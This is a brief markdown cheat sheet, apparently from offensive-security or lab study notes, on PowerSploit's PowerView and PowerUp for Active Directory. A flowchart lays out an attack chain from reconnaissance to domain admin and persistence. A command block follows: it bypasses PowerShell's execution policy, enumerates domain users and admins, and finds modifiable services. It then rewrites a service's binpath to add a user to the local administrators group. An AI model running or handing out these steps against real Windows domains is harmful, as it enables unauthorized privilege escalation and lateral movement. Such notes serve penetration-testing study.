### PowerView (Powersploit)
```mermaid
flowchart LR
    %% Node Styling
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff;
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff;

    A[Reconnaissance] --> B[Enumeration]
    B --> C[Local Privilege Escalation]
    C --> D[Admin Reconnaissance]
    D --> E[Lateral Movement]
    E --> F[Domain Admin]
    F --> G[Cross-Domain]
    G --> H[Persistence]

    %% Apply highlight to critical milestone
    class C critical;
```

- Invoke the powerup module by using `powershell ep bypass`
```sh
net user /domain
net localgroup administrators
GetModifiableService -Verbose #use the AbuseFunction property 
Invoke-AllChecks #one command for all, checks the modifiable service as well
sc.exe qc <servicename>
sc.exe config <servicename> binpath="net localgroup administrators cyberwarfare\employee /add"
Restart-Service <servicename> #might give error, but now net localgroup administrators has employee
```